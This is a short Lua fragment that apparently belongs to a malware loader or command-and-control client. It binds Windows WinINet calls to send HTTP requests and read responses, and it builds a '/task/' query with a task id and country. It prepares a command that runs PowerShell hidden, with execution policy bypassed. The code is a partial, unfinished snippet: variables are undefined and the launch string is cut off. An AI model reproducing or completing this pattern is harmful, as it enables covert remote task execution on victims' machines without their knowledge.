local ffi = require("ffi")
local route = "/task/"
local query = "taskId=" .. id .. "&country=" .. country
local send = ffi.C.HttpSendRequestW
local read = ffi.C.InternetReadFile
local launch = 'powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File "'
